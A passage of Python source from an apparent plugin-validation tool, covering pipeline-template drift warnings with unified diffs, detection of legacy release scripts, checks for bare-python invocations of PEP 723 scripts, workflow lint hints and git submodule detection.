        params = _params_from_manifest(manifest_data)
    except Exception:  # noqa: BLE001 — _params_from_manifest is an external helper; any failure here just disables the optional drift check, never the run
        return

    # SECURITY (TRDD-02e1672b): the `cpv.allow_pipeline_drift` suppression key
    # has been REMOVED — a plugin must not be able to silence CPV's
    # pipeline-drift findings from its own config (a malicious author could
    # list every drifted file and self-approve). Drift is ALWAYS reported
    # (WARNING, non-blocking); intentional drift is the maintainer's call to
    # live with the advisory, not to suppress it.

    # Resolve the plugin's pipeline PROFILE (TRDD-e9f13df1, issues #130 / #118-d2).
    # The profile is a SELECTOR, never a SUPPRESSOR: it decides WHICH canon a
    # file's divergence is judged against (and therefore which RECOMMENDATION
    # text the WARNING carries), but it never silences a finding. A non-standard
    # profile recognizes specific files as intentional, profile-mandated
    # divergences (no "migrate/downgrade" message); every other canon file is
    # still compared against the standard template exactly as before. Resolution
    # fails SAFE to `standard` on any error — current behavior, no suppression.
    try:
        from cpv_pipeline_profile import resolve_pipeline_profile

        profile = resolve_pipeline_profile(plugin_root)
    except Exception:  # noqa: BLE001 — profile resolution is advisory; any failure falls back to `standard` (unchanged behavior, no suppression)
        profile = "standard"
    by_design_files = _PROFILE_BY_DESIGN_DRIFT.get(profile, frozenset())

    # INTENTIONAL-DIVERGENCE manifest declaration (issue #144Ba). A maintainer
    # may list specific shared-canon files they have deliberately customized
    # under `cpv.pipeline.intentional_divergence`. For such a file the drift
    # detector still EMITS an auditable informational note (the divergence is
    # never invisible), but DROPS the "/cpv-upgrade-plugin / --force-templates"
    # recommendation — force-templating a deliberately-customized file would
    # REGRESS it (the #144/#145 incident). This is a NUDGE selector, NOT a
    # finding suppressor: the note is still produced, and it has no effect on
    # any other validation or on the security scanner. Resolution fails SAFE to
    # the empty set (no behavior change) on any error.
    try:
        from cpv_pipeline_profile import resolve_intentional_divergence

        intentional_divergence = resolve_intentional_divergence(plugin_root)
    except Exception:  # noqa: BLE001 — advisory; any failure means no file is marked divergent (the unchanged default), never a suppression
        intentional_divergence = frozenset()

    # binary-release STRUCTURAL recognition (#115 / Piece C2a). For a
    # binary-release plugin, the release workflow is toolchain-specific and can
    # NEVER byte-match the standard `gen_release_yml`, so the standard byte-
    # compare would forever emit the false "missing standard release.yml" drift
    # flag. Instead we judge it STRUCTURALLY: a CANONICAL binary-release release
    # workflow (SHA-pinned third-party actions + least-privilege split + a
    # checksum step + a build matrix) clears the release.yml drift WARNING; a
    # DEFICIENT one (missing any of the four) still WARNs, naming the missing
    # requirement(s). This is a SELECTOR, never a SUPPRESSOR (TRDD-02e1672b):
    # declaring binary-release HOLDS the plugin to the binary-release canon — a
    # deficient workflow is never silenced. Resolution fails SAFE (treated as
    # NON-canonical → keeps the by-design WARNING) on any error.
    br_release_canonical = False
    br_missing_requirements: list[str] = []
    br_release_workflow: Path | None = None
    if profile == "binary-release":
        try:
            from cpv_pipeline_profile import (
                binary_release_canonical_status,
                binary_release_release_workflow,
            )

            br_release_workflow = binary_release_release_workflow(plugin_root)
            br_release_canonical, br_missing_requirements = binary_release_canonical_status(plugin_root)
        except Exception:  # noqa: BLE001 — recognition is advisory; any failure leaves the by-design WARNING in place (conservative), never suppresses
            br_release_canonical = False
            br_missing_requirements = []
            br_release_workflow = None

    # Per-file emission with embedded unified diff.
    #
    # Issue #21 ask #3: instead of one consolidated warning naming six files,
    # emit one warning per drifted file containing the unified diff hunks
    # (with @@ line markers) so the reader can immediately see WHICH lines
    # drifted, not just WHICH files. Severity stays WARNING — escalation to
    # MAJOR is the job of validate_workflow_path_refs (issue #21 ask #2),
    # which targets a NARROWER subset (broken paths/globs in workflow run:
    # bodies), not whole-file template drift.
    for rel_path, gen_func_name in _CANONICAL_PIPELINE_FILES:
        target = plugin_root / rel_path
        if not target.is_file():
            # Task G (review): .mega-linter.yml points PYTHON_RUFF_CONFIG_FILE /
            # PYTHON_BANDIT_CONFIG_FILE at these two files. Deleting one silently
            # drops the canonical rule set (linters fall back to their own
            # defaults), so a missing one is drift whenever the plugin ships the
            # canonical mega-linter config. Other missing files stay silent
            # (validate_pipeline_readiness flags those).
            if rel_path in _MEGALINTER_RULE_CONFIGS and (plugin_root / ".mega-linter.yml").is_file():
                report.warning(
                    f"[RC-PIPELINE-DRIFT-001] {rel_path} is missing, but .mega-linter.yml "
                    f"points at it: the canonical lint/security rule set is not applied. "
                    f"Restore it with `/cpv-upgrade-plugin` (or "
                    f"`generate_plugin_repo.py --force-templates`).",
                    file=rel_path,
                )
            # Issue #306: publish.py imports the network helper but it is absent, so
            # its ImportError fallback runs every git push / gh release with no retry.
            # MAJOR (main agent kept the triage severity). Skipped for remote-validation
            # (triage decision 6, confirmed by the main agent after the Lane C batch 1
            # round 2 check): that canon does not ship the helper, and the canon
            # remote-validation publish.py itself imports it inside try/except
            # ImportError with fallback shims, so the missing helper is benign by design
            # there; flagging it would fail CPV on its own generator output.
            if (
                rel_path == _NETWORK_RESILIENCE_REL
                and profile != "remote-validation"
                and _publish_imports_network_resilience(plugin_root)
            ):
                report.major(
                    "[RC-PUBLISH-NETWORK-HELPER-001] scripts/publish.py imports cpv_network_resilience "
                    "but scripts/cpv_network_resilience.py is missing: its ImportError fallback runs "
                    "git push and gh release with no retry, silently. Restore the helper with "
                    "`/cpv-upgrade-plugin` (or `generate_plugin_repo.py --force-templates`).",
                    file=rel_path,
                )
            continue
        try:
            actual_content = target.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        gen_func = getattr(gen_module, gen_func_name, None)
        if gen_func is None:
            continue
        # Issue #257 item 4: notify-marketplace.yml carries two per-plugin VALUES
        # (MARKETPLACE_OWNER / MARKETPLACE_REPO) absent from plugin.json; render with
        # the values the file declares (well-formed only, see the helper). Computed
        # OUTSIDE the try below ON PURPOSE: the helper never raises, and a failure
        # must not reach that broad except, which would skip the file's drift check
        # (fail-open). On any error the helper returns params unchanged, so the
        # default render differs and drift is still reported.
        gen_params = _params_with_notify_values(params, plugin_root) if rel_path == _NOTIFY_RENDER_REL else params
        try:
            # Some gen_* are unparameterized; introspect the signature instead
            # of guessing. A gen_* that ALSO declares a `profile` parameter
            # (currently `gen_publish_py`, TRDD-e9f13df1 / #128) is compared
            # against the PROFILE-APPROPRIATE variant: a `submodule-build`
            # plugin's publish.py is byte-compared against the submodule-aware
            # variant, so a correct one CLEARS (no WARNING) while a
            # submodule-build plugin still carrying the STALE standard publish.py
            # still differs (and the by-design branch below emits the neutral,
            # no-downgrade WARNING). The profile is a SELECTOR (which canon to
            # compare against), never a suppressor — a non-matching file always
            # still WARNs.
            import inspect

            sig = inspect.signature(gen_func)
            if not sig.parameters:
                expected_content = gen_func()
            elif "profile" in sig.parameters:
                # gen_params in every branch (task G round 3): a 2-arg generator
                # rendering the notify file must see the same values as a 1-arg one.
                expected_content = gen_func(gen_params, profile)
            else:
                expected_content = gen_func(gen_params)
        except Exception:  # noqa: BLE001 — gen_func is an arbitrary template generator; a failure in one just skips that file's drift check
            continue
        if actual_content == expected_content:
            continue

        # binary-release release.yml STRUCTURAL recognition (#115 / Piece C2a).
        # A binary-release plugin's release workflow is toolchain-specific and
        # can NEVER byte-match `gen_release_yml`, so the standard byte-compare
        # above will always report it as drifted. Judge it STRUCTURALLY instead:
        #   * CANONICAL (all four invariants met) → it is recognized as the
        #     binary-release canon, NOT a "missing standard release.yml" gap —
        #     emit NO drift WARNING for this file (clear the false flag).
        #   * DEFICIENT (missing ≥1 invariant) → STILL WARN, naming the missing
        #     requirement(s). This is the SELECTOR behavior (TRDD-02e1672b):
        #     declaring binary-release HOLDS the plugin to the binary-release
        #     canon — a deficient workflow is never silenced.
        # We only short-circuit when this very release.yml IS the plugin's
        # binary-release workflow (it satisfies the matrix+upload+SHA256SUMS
        # co-occurrence). If the binary build lives in a differently-named
        # workflow (e.g. memgrep-release.yml) and this release.yml is something
        # else, fall through to the normal by-design / drift handling below.
        if (
            profile == "binary-release"
            and rel_path == ".github/workflows/release.yml"
            and br_release_workflow is not None
            and br_release_workflow == target
        ):
            if br_release_canonical:
                # Canonical binary-release workflow — recognized, not drift.
                continue
            report.warning(
                f"[RC-PIPELINE-DRIFT-001] {rel_path} is this plugin's "
                f"`binary-release` workflow but is NOT yet a CANONICAL "
                f"binary-release release workflow — it is missing: "
                f"{', '.join(br_missing_requirements)}. A binary-release "
                f"workflow is toolchain-specific and cannot byte-match the "
                f"standard `release.yml` template, so CPV judges it "
                f"STRUCTURALLY: it must SHA-pin every third-party action, split "
                f"least-privilege permissions (build job `contents: read`, "
                f"exactly one job `contents: write`), produce a `SHA256SUMS` "
                f"(or per-asset `.sha256`) checksum, and build a `matrix` over "
                f"targets (the janitor `memgrep-release.yml` shape). Add the "
                f"missing requirement(s) above. This WARNING is advisory and "
                f"non-blocking; the `binary-release` profile is a SELECTOR, not "
                f"a suppressor (TRDD-02e1672b) — it cannot silence a finding, "
                f"and a deficient workflow is held to the canon.",
                file=rel_path,
            )
            continue

        # Build a unified diff. Cap at ±10 hunks per file or 200 diff lines
        # total per emission so the message stays readable. The diff is
        # produced with `lineterm=""` per Python docs — every yielded hunk
        # line already contains its own newline, so no double-newlines and
        # no trailing-LF noise.
        diff_iter = difflib.unified_diff(
            expected_content.splitlines(),
            actual_content.splitlines(),
            fromfile=f"canonical/{rel_path}",
            tofile=f"plugin/{rel_path}",
            lineterm="",
            n=3,
        )
        diff_lines: list[str] = []
        hunk_count = 0
        max_hunks = 10
        max_diff_lines = 200
        truncated = False
        for hunk_line in diff_iter:
            if hunk_line.startswith("@@"):
                hunk_count += 1
                if hunk_count > max_hunks:
                    truncated = True
                    break
            if len(diff_lines) >= max_diff_lines:
                truncated = True
                break
            diff_lines.append(hunk_line)

        diff_body = "\n".join(diff_lines)
        if truncated:
            diff_body += (
                f"\n... (diff truncated at {max_hunks} hunks / "
                f"{max_diff_lines} lines — full diff: "
                f"`diff -u <canonical> {rel_path}`)"
            )

        # INTENTIONAL DIVERGENCE (issue #144Ba) — checked BEFORE the
        # recommendation branches. The maintainer declared THIS file in
        # `cpv.pipeline.intentional_divergence`: it is deliberately customized
        # away from canon, and force-templating it would REGRESS that
        # customization (the #144/#145 incident). So we drop the upgrade NUDGE
        # for this file and emit an auditable INFORMATIONAL note instead — the
        # divergence stays VISIBLE (never silently suppressed) and is
        # non-blocking. This does not touch the ahead-of-canon "would DOWNGRADE"
        # guidance for UNMARKED files, nor any other validation; it is a nudge
        # selector, not a finding suppressor (the note is still produced).
        if rel_path in intentional_divergence:
            report.info(
                f"[RC-PIPELINE-DRIFT-001] {rel_path} differs from the canonical "
                f"CPV standard, but the plugin DECLARES it as an intentional "
                f"divergence (`cpv.pipeline.intentional_divergence`) — not "
                f"recommending an upgrade. This file is deliberately customized; "
                f"force-templating it (via `/cpv-upgrade-plugin` or "
                f"`--force-templates`) would REGRESS that customization, so the "
                f"upgrade nudge is intentionally withheld. The divergence is "
                f"recorded here for audit; review the diff if the customization "
                f"is no longer wanted (then remove the declaration to re-enable "
                f"the upgrade nudge).\n"
                f"Unified diff (canonical → plugin):\n{diff_body}",
                file=rel_path,
            )
            continue

        # Pick the recommendation text. THREE cases, in priority order
        # (TRDD-e9f13df1, issues #130 / #118-d2). NONE of these suppress the
        # WARNING — every drifted file still emits one; only the guidance
        # differs, and never tells a plugin to DOWNGRADE.
        #
        # 1. PROFILE BY-DESIGN (#130 / #128 / #115) — the file's divergence is
        #    mandated by the plugin's non-standard pipeline profile (e.g. a
        #    remote-validation plugin's publish.py drives the remote gate, not a
        #    vendored validator; its pre-push is the process-ancestry gate). We
        #    recognize this as intentional and tell the maintainer to keep it /
        #    upstream it — NEVER to run `--force-templates` (which would
        #    re-vendor the validators the plugin deliberately removed, or
        #    clobber its submodule-aware publish.py).
        # 2. AHEAD / mixed (#118-d2) — for a standard-canon file, a real
        #    ahead/behind determination from the diff direction. AHEAD (plugin
        #    carries hardening canon lacks) or MIXED (hardening on BOTH sides,
        #    ambiguous) → upstream or accept; default to this SAFE message so an
        #    ahead-of-canon plugin is never told to downgrade.
        # 3. BEHIND / plain (#118-d2) — canon carries hardening the plugin lacks
        #    (BEHIND), OR the file is simply stale with no hardening signal on
        #    either side (PLAIN — today's ordinary case) → migrate. This is the
        #    only branch that recommends `--force-templates`. The PLAIN path
        #    preserves today's EXACT behavior for a standard plugin so a
        #    behind-canon file is still told to upgrade (FN-safety: no
        #    regression for the common case).
        direction = _classify_drift_direction(diff_lines)
        if rel_path in by_design_files:
            recommendation = (
                f"This file's divergence is BY DESIGN for the plugin's "
                f"`{profile}` pipeline profile. CPV recognizes the "
                f"profile-mandated shape (e.g. a remote-validation plugin's "
                f"publish.py/CI drive the remote `cpv-remote-validate --strict` "
                f"gate instead of a vendored validator, and its pre-push is the "
                f"process-ancestry gate — a stronger alternative to the env-var "
                f"gate; a submodule-build plugin's publish.py is submodule-aware; "
                f"a binary-release plugin's release.yml builds and attaches "
                f"binary assets). Do NOT run `--force-templates` for this file — "
                f"it would downgrade your by-design architecture (e.g. re-vendor "
                f"the CPV validators you deliberately removed). Keep this file, "
                f"or upstream any further hardening. This WARNING is advisory and "
                f"non-blocking; the `{profile}` profile is a SELECTOR (which canon "
                f"to compare against), not a suppressor — it cannot silence a "
                f"finding (TRDD-02e1672b). The genuinely-shared canon (SHA-pinned "
                f"actions, least-privilege permissions, the notify chain, version "
                f"consistency, atomic push) is still fully enforced."
            )
        elif direction in ("ahead", "mixed"):
            # AHEAD-or-ambiguous: the plugin is at or above canon on this file
            # (issue #22 / #118-d2) — hardening on the plugin side (AHEAD) or on
            # BOTH sides (MIXED). NEVER suggest regressing it. The phrases below
            # are still backed by real template facts (the canon templates DO
            # SHA-pin actions, atomic-push, etc.), so the #118-d1 over-promise
            # guard stays satisfied.
            recommendation = (
                "This file appears to be at or AHEAD of canon (it carries "
                "hardening — SHA-pinned actions, atomic push, "
                "actionlint/commitlint gates, per-job timeout-minutes, "
                "SBOM/provenance, or a MARKETPLACE_PAT preflight — that the "
                "canonical template does not, or the direction is ambiguous). "
                "Do NOT run `--force-templates`: it would DOWNGRADE this file. "
                "Review the unified diff; if your version is strictly above "
                "canon, consider opening an upstream PR to fold your hardening "
                "into the canonical template so the gap clears at the source. "
                "This WARNING is advisory and non-blocking; it cannot be "
                "suppressed via plugin config (TRDD-02e1672b)."
            )
        else:
            # BEHIND or PLAIN (#118-d2): canon carries hardening this file lacks
            # (BEHIND), or the file is simply stale with no hardening signal
            # either way (PLAIN — the ordinary case, unchanged from today).
            # NOTE: the parenthetical below describes what canon bundles
            # ACROSS the pipeline as a whole — it must stay truthful to the
            # generated templates (gen_ci_yml / gen_release_yml /
            # gen_notify_marketplace_yml). ci.yml carries the actionlint +
            # commitlint gates and the macOS test matrix; release.yml carries
            # the SBOM + build-provenance attestation + per-asset SHA256SUMS;
            # ALL three workflows are SHA-pinned, carry per-job
            # timeout-minutes, and env-sanitize the github.* expressions their
            # run blocks consume. Do not list a feature here that the
            # templates do not actually emit (issue #118 defect 1).
            recommendation = (
                "Run `/cpv-upgrade-plugin` (or `uvx --from "
                "git+https://github.com/Emasoft/claude-plugins-validation "
                "--with pyyaml cpv-remote-validate standardize <plugin> "
                "--fix --force-templates`) to migrate "
                "to the latest standard. Canon now bundles: idempotent "
                "publish.py with atomic push; SHA-pinned actions, per-job "
                "timeout-minutes, and env-sanitized run blocks across ci.yml, "
                "release.yml, and notify-marketplace.yml; actionlint + "
                "commitlint gates and a macOS test matrix in ci.yml; and an "
                "SBOM, a build-provenance attestation, and per-asset "
                "SHA256SUMS in release.yml. CAUTION: if you have deliberately "
                "customized this shared-canon file, `--force-templates` will "
                "OVERWRITE (and therefore REGRESS) your changes — to keep an "
                "intentional customization and silence this nudge, declare the "
                "file in `cpv.pipeline.intentional_divergence` in your "
                "plugin.json (the upgrade flow then skips force-overwriting it)."
            )
        report.warning(
            f"[RC-PIPELINE-DRIFT-001] Plugin pipeline differs from the "
            f"canonical CPV standard in {rel_path}. {recommendation}\n"
            f"Unified diff (canonical → plugin):\n{diff_body}",
            file=rel_path,
        )


# Legacy pipeline scripts that older `generate_plugin_repo` versions emitted
# but that publish.py now subsumes. Plugins upgraded to the canonical pipeline
# should NOT keep these around — invoking them bypasses the 14 publish gates
# (security scans, gh-auth precheck, integrity manifest, idempotency, etc.).
#
# Each entry: (relative-path, replaced-by, why-it's-legacy).
# Severity emitted by `validate_legacy_pipeline_scripts`: MINOR — informational,
# does not block publish; the fixer agent moves these to scripts_dev/ on the
# `/cpv-upgrade-plugin` path.
_LEGACY_PIPELINE_SCRIPTS: tuple[tuple[str, str, str], ...] = (
    (
        "scripts/bump_version.py",
        "scripts/publish.py --patch / --minor / --major",
        "publish.py owns version bumping — Gate 7 reads the remote tag and calls bump_semver() idempotently",
    ),
    (
        "scripts/release.sh",
        "scripts/publish.py",
        "publish.py is the canonical 14-gate release pipeline; .sh blocks Windows users",
    ),
    (
        "scripts/release.py",
        "scripts/publish.py",
        "publish.py is the canonical 14-gate release pipeline",
    ),
    (
        "scripts/publish.sh",
        "scripts/publish.py",
        "publish.py replaces publish.sh; .sh blocks Windows users",
    ),
    (
        "scripts/lint.sh",
        ".github/workflows/ci.yml + publish.py Gate 4 (lint)",
        "linting runs in CI on every push and inside publish.py Gate 4 — lint.sh is a pre-CPV-pipeline artefact",
    ),
    (
        "scripts/setup-hooks.sh",
        "scripts/setup-hooks.py",
        "setup-hooks.py is cross-platform Python; .sh blocks Windows users",
    ),
    (
        "scripts/compute_hashes.py",
        "scripts/publish.py Gate 8 (integrity manifest)",
        "publish.py Gate 8 generates and signs the integrity manifest; "
        "third-party plugins should NOT ship a hash computer",
    ),
    (
        "scripts/verify_hashes.py",
        "scripts/publish.py Gate 8 verification",
        "publish.py verifies hashes during the release; downstream verifiers live in CPV's _plugin_verify_hashes.py",
    ),
    (
        "scripts/changelog.py",
        "scripts/publish.py Gate 9 (git-cliff)",
        "publish.py Gate 9 invokes git-cliff with the cliff.toml emitted by the canonical pipeline",
    ),
    (
        "scripts/generate_changelog.py",
        "scripts/publish.py Gate 9",
        "publish.py Gate 9 generates CHANGELOG.md",
    ),
    (
        "scripts/check_version.py",
        "scripts/publish.py Gate 7",
        "publish.py Gate 7 validates version consistency across plugin.json, marketplace.json, pyproject.toml, etc.",
    ),
    (
        "scripts/install.sh",
        "Documentation in README + claude plugin install",
        "users install via `claude plugin install` — install.sh is a pre-pipeline artefact",
    ),
)


def validate_legacy_pipeline_scripts(plugin_root: Path, report: ValidationReport) -> None:
    """Emit a MINOR finding for every known-legacy pipeline script that
    survives in the plugin's `scripts/` folder.

    Older versions of `generate_plugin_repo.py` shipped helpers
    (bump_version.py, release.sh, lint.sh, etc.) that have since been
    subsumed by publish.py's 14-gate pipeline. Plugins migrated via
    `/cpv-upgrade-plugin` MUST have these removed — leaving them around
    invites users to invoke the legacy entry-point and skip the canonical
    gates (security scans, gh-auth precheck, integrity manifest,
    idempotent commit/tag/push, etc.).

    Severity is MINOR (not MAJOR) so the finding is informational and
    does not block publishing — the fixer's `--upgrade` flow moves the
    files to `scripts_dev/` (preservation guardrail) instead of deleting
    them, then the user can decide whether to delete after verifying.

    Skipped on CPV self-scan (CPV is the canonical source — the listed
    files don't exist at CPV root anyway, but the early-return keeps the
    rule cheap on every CPV-self lint pass).
    """
    # Skip CPV self-scan.
    try:
        from validate_security import is_cpv_self_scan

        if is_cpv_self_scan(plugin_root):
            return
    except ImportError:
        plugin_json = plugin_root / ".claude-plugin" / "plugin.json"
        if plugin_json.is_file():
            try:
                manifest_data = json.loads(plugin_json.read_text(encoding="utf-8"))
                if isinstance(manifest_data, dict) and manifest_data.get("name") == "claude-plugins-validation":
                    return
            except (OSError, json.JSONDecodeError):
                pass

    for rel_path, replaced_by, reason in _LEGACY_PIPELINE_SCRIPTS:
        target = plugin_root / rel_path
        if not target.is_file():
            continue
        report.minor(
            f"[RC-LEGACY-PIPELINE-001] Legacy pipeline script `{rel_path}` is "
            f"obsoleted by `{replaced_by}` — {reason}. The fixer can move it "
            f"to scripts_dev/ via `/cpv-upgrade-plugin` (preservation guardrail: "
            f"the legacy file is moved, not deleted, so the user can review "
            f"before final removal).",
            rel_path,
        )


_PEP723_BLOCK_RE = re.compile(
    r"^# /// script\s*\n(?P<body>(?:^#.*\n)*?)^# ///\s*$",
    re.MULTILINE,
)
_PEP723_DEPS_RE = re.compile(
    r"^#\s*dependencies\s*=\s*\[(?P<deps>.*?)\]",
    re.MULTILINE | re.DOTALL,
)
_PYTHON_STDLIB_PREFIXES: tuple[str, ...] = (
    # Conservative subset — anything else is treated as needing a venv.
    "argparse",
    "ast",
    "asyncio",
    "base64",
    "bisect",
    "collections",
    "concurrent",
    "contextlib",
    "copy",
    "csv",
    "dataclasses",
    "datetime",
    "difflib",
    "enum",
    "errno",
    "fnmatch",
    "functools",
    "glob",
    "gzip",
    "hashlib",
    "heapq",
    "hmac",
    "html",
    "http",
    "importlib",
    "inspect",
    "io",
    "ipaddress",
    "itertools",
    "json",
    "logging",
    "math",
    "mimetypes",
    "multiprocessing",
    "operator",
    "os",
    "pathlib",
    "pickle",
    "platform",
    "pprint",
    "queue",
    "random",
    "re",
    "secrets",
    "select",
    "shlex",
    "shutil",
    "signal",
    "socket",
    "sqlite3",
    "ssl",
    "stat",
    "string",
    "struct",
    "subprocess",
    "sys",
    "tempfile",
    "textwrap",
    "threading",
    "time",
    "tomllib",
    "traceback",
    "types",
    "typing",
    "unicodedata",
    "unittest",
    "urllib",
    "uuid",
    "venv",
    "warnings",
    "weakref",
    "xml",
    "zipfile",
    "zlib",
)


def _pep723_has_runtime_deps(body: str) -> bool:
    """True when a PEP 723 metadata block declares ≥ 1 non-stdlib dependency.

    Body is the inline-comment block between `# /// script` and `# ///`. We
    parse the `dependencies = [ ... ]` list and check each entry's leading
    package-name token against the conservative stdlib prefix list. An empty
    list (`dependencies = []`) is fine — no `uv run` needed because the
    script imports nothing extra.
    """
    deps_match = _PEP723_DEPS_RE.search(body)
    if not deps_match:
        return False
    deps_str = deps_match.group("deps")
    # Strip per-line comment leaders and quotes; collect package-name tokens.
    cleaned = re.sub(r"^\s*#\s?", "", deps_str, flags=re.MULTILINE)
    for raw in cleaned.split(","):
        token = raw.strip().strip("\"'")
        if not token:
            continue
        # Slice off version/extra markers (e.g. "ruamel.yaml>=0.18", "pkg[opt]>=1").
        pkg = re.split(r"[<>=!~\[;]", token, maxsplit=1)[0].strip()
        if not pkg:
            continue
        # Top-level module name (e.g. "ruamel.yaml" → "ruamel" — close enough).
        head = pkg.split(".")[0].lower().replace("-", "_")
        if head not in _PYTHON_STDLIB_PREFIXES:
            return True
    return False


def validate_pep723_invocations(plugin_root: Path, report: ValidationReport) -> None:
    """Emit MAJOR for `python <script.py>` invocations of PEP 723 scripts.

    Background (reported 2026-05-09): cpv-plugin-creator-agent scaffolded scripts that
    declare runtime dependencies via a PEP 723 inline-script metadata block
    (``# /// script ... # ///``), but the generated invocations in commands /
    agents / skills / hooks / README used bare ``python <script>`` /
    ``python3 <script>`` instead of ``uv run <script>``. Bare ``python`` ignores
    the inline metadata block, so the script ImportErrors on the first
    non-stdlib import the moment a user runs it. The plugin "looks valid" to
    every static check yet is broken at runtime for anyone whose Python env
    lacks the listed deps.

    Detection:
      1. Walk ``scripts/*.py`` for the regex
         ``^# /// script\\s*\\n(?:^#.*\\n)*?^# ///\\s*$``.
      2. For each script with a non-empty ``dependencies`` list (i.e. NOT
         ``dependencies = []``) AND at least one non-stdlib package, record
         the relative path + basename.
      3. Walk every ``commands/*.md``, ``agents/*.md``, ``skills/**/SKILL.md``,
         ``skills/**/references/*.md``, ``hooks/hooks.json``, ``.mcp.json``,
         ``.lsp.json``, and the plugin's ``README.md`` for invocations
         matching ``\\bpython3?\\s+[^\\n]*<script-basename>``.
      4. Flag every bare-python invocation as MAJOR
         ``[RC-PEP723-INVOCATION-001]``. Use the FIX hint to point at
         ``uv run <script>`` (or ``uv run --with <deps> python <script>`` if
         the plugin author insists on the explicit-deps form).

    Severity is MAJOR — silent runtime breakage for end users is much worse
    than the build-time noise of a wrong invocation pattern. The fixer's
    cpv-codemod already supports a ``python-to-uv-run`` transform; the
    upgrade flow chains it after the validator's report.
    """
    scripts_dir = plugin_root / "scripts"
    if not scripts_dir.is_dir():
        return

    pep723_scripts: list[tuple[str, str]] = []  # [(rel_path, basename)]
    for py_file in sorted(scripts_dir.glob("*.py")):
        try:
            text = py_file.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        match = _PEP723_BLOCK_RE.search(text)
        if not match:
            continue
        if not _pep723_has_runtime_deps(match.group("body")):
            continue
        rel = str(py_file.relative_to(plugin_root))
        pep723_scripts.append((rel, py_file.name))

    if not pep723_scripts:
        return

    # Where to look for invocations. Skip ``scripts_dev/`` (gitignored dev
    # scratch — not shipped) and the script files themselves.
    candidate_files: list[Path] = []
    for sub in ("commands", "agents", "skills", "hooks"):
        d = plugin_root / sub
        if d.is_dir():
            candidate_files.extend(p for p in d.rglob("*.md") if p.is_file())
            candidate_files.extend(p for p in d.rglob("*.json") if p.is_file())
    for top_file in (".mcp.json", ".lsp.json", "README.md"):
        f = plugin_root / top_file
        if f.is_file():
            candidate_files.append(f)

    # Build one regex per script — match `python` or `python3` followed by
    # optional flags + any path that ends with the script's basename.
    bare_python_patterns = {
        basename: re.compile(
            rf"\bpython3?\b(?!\s+(?:-c|-m)\b)(?:\s+-[A-Za-z]+)*\s+\S*{re.escape(basename)}\b",
        )
        for _rel, basename in pep723_scripts
    }
    # `uv run python <script>` is acceptable — uv's environment satisfies
    # PEP 723 deps. Detect the prefix to avoid false positives.
    uv_prefix = re.compile(r"\b(?:uvx?|pipx)\s+(?:run\s+)?(?:--[a-z\-]+\s+\S+\s+)*", re.IGNORECASE)

    for cand in sorted(set(candidate_files)):
        try:
            content = cand.read_text(encoding="utf-8", errors="replace")
        except OSError:
            continue
        rel_cand = str(cand.relative_to(plugin_root))
        for line_no, line in enumerate(content.splitlines(), start=1):
            for basename, pat in bare_python_patterns.items():
                m = pat.search(line)
                if not m:
                    continue
                # Skip if a uv/uvx/pipx prefix immediately precedes the python token.
                pre = line[: m.start()]
                if uv_prefix.search(pre[-100:]):  # 100-char lookback
                    continue
                report.major(
                    f"[RC-PEP723-INVOCATION-001] Bare `python {basename}` "
                    f"invocation in {rel_cand}:{line_no} — `scripts/{basename}` "
                    f"declares PEP 723 inline runtime deps that bare python "
                    f"ignores. Replace with `uv run scripts/{basename}` (or "
                    f"`uv run --with <deps> python scripts/{basename}` if the "
                    f"plugin author wants explicit deps). The cpv-codemod "
                    f"`python-to-uv-run` transform applies the fix in bulk.",
                    rel_cand,
                    line_no,
                )


def validate_workflow_best_practices(plugin_root: Path, report: ValidationReport) -> None:
    """Check GitHub workflow files for common anti-patterns."""
    workflows_dir = plugin_root / ".github" / "workflows"
    if not workflows_dir.is_dir():
        return
    for wf in workflows_dir.glob("*.yml"):
        try:
            content = wf.read_text(encoding="utf-8", errors="replace")
        except (OSError, UnicodeDecodeError):
            continue
        rel = str(wf.relative_to(plugin_root))
        # Check for uv pip install --system (should use uvx)
        if "uv pip install --system" in content:
            report.nit(f"{rel}: uses 'uv pip install --system' — prefer 'uvx' for reproducible installs", rel)
        # Check for unpinned actions/checkout
        if "actions/checkout@" not in content and "actions/checkout" in content:
            report.nit(f"{rel}: uses 'actions/checkout' without version pin — pin to '@v4' or similar", rel)


# =============================================================================
# Submodule + Language + Lockfile Detection (TRDD-79638eb6)
# =============================================================================


def is_plugin_in_submodule(plugin_root: Path) -> Path | None:
    """Detect if plugin_root is registered as a git submodule of a parent repo.

    Walks up the parent chain from plugin_root looking for any ancestor
    directory that contains a .gitmodules file AND references this plugin's
    relative path as a submodule target.

    Why this matters: when a plugin lives inside a parent repo as a submodule,
    the parent repo's CI will not run the plugin's own workflows automatically
    — the plugin must be released/validated independently. Users are often
    surprised by this.

    Args:
        plugin_root: Absolute path to the plugin directory.

    Returns:
        Path to the parent repo root if the plugin is a submodule, else None.
        The returned path is the directory containing .gitmodules that lists
        this plugin.
    """
    try:
        plugin_abs = plugin_root.resolve()
    except OSError:
        return None

    # Walk up the parent chain. Stop at filesystem root.
    current = plugin_abs.parent
    while True:
        gitmodules = current / ".gitmodules"
        if gitmodules.is_file():
            try:
                content = gitmodules.read_text(encoding="utf-8", errors="replace")
            except OSError:
                content = ""
            # Collect every "path = <relative>" entry in the .gitmodules file.
            # A submodule section looks like:
            #     [submodule "some-name"]
            #         path = some/rel/path
            #         url = https://...
            submodule_paths: list[str] = []
            for line in content.splitlines():
                stripped = line.strip()
                if stripped.startswith("path") and "=" in stripped:
                    _, _, val = stripped.partition("=")
                    submodule_paths.append(val.strip())

            # Compute plugin_abs relative to the candidate parent dir, in POSIX form.
            try:
                rel = plugin_abs.relative_to(current)
            except ValueError:
                rel = None

            if rel is not None:
                rel_posix = rel.as_posix()
                if rel_posix in submodule_paths:
                    return current

        # Stop at filesystem root — current.parent == current means we've bottomed out.
        if current.parent == current:
            return None
        current = current.parent


def validate_submodule_containment(plugin_root: Path, report: ValidationReport) -> None:
    """Emit INFO when the plugin lives inside a parent repo as a git submodule.

    Parent repos do not run their submodules' CI — users need to know they
    must trigger the plugin's own release pipeline independently.
    """
    parent = is_plugin_in_submodule(plugin_root)
    if parent is None:
        return
    try:
        parent_display = str(parent)
    except Exception:  # noqa: BLE001 — str() on a Path is pathological; degrade the INFO message rather than crash the run
        parent_display = "<parent>"
    report.info(
        f"Plugin is a submodule of {parent_display}. Parent repo CI will not run this plugin's pipeline automatically."
    )


def validate_project_languages(plugin_root: Path, report: ValidationReport) -> dict[str, Path]:
    """Detect and report which languages the plugin uses.

